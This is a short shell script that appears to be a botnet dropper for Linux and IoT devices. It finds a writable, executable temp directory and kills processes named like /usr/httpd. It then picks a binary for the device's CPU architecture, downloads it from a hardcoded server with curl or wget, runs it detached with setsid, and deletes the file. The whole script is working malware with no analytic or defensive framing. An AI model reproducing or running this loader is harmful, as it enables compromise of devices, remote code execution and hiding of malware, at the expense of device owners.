#!/bin/sh
SRV=http://1.1.1.1
for t in /tmp /var/tmp /dev/shm; do
  printf '#!/bin/sh\nexit 0\n' > "$t/.p$$" 2>/dev/null
  chmod 755 "$t/.p$$" 2>/dev/null
  if "$t/.p$$" >/dev/null 2>&1; then rm -f "$t/.p$$"; cd "$t"; break; fi
  rm -f "$t/.p$$" 2>/dev/null
done
for p in /proc/[0-9]*; do
  n=$(cat "$p/comm" 2>/dev/null)
  case "$n" in
    /usr/httpd*) kill -KILL "${p##*/}" 2>/dev/null;;
  esac
done
arch=$(uname -m 2>/dev/null)
case "$arch" in
  x86_64|amd64) F=nx64 ;;
  aarch64|arm64) F=na64 ;;
  armv7*|arm*) F=narm ;;
  mipsel*) F=nmpsl ;;
  mips*) F=nmips ;;
esac
rm -f .n
curl -s -o .n "$SRV/bin/$F" || wget -q -O .n "$SRV/bin/$F"
chmod 755 .n
setsid ./.n >/dev/null 2>&1 &
sleep 1
rm -f .n
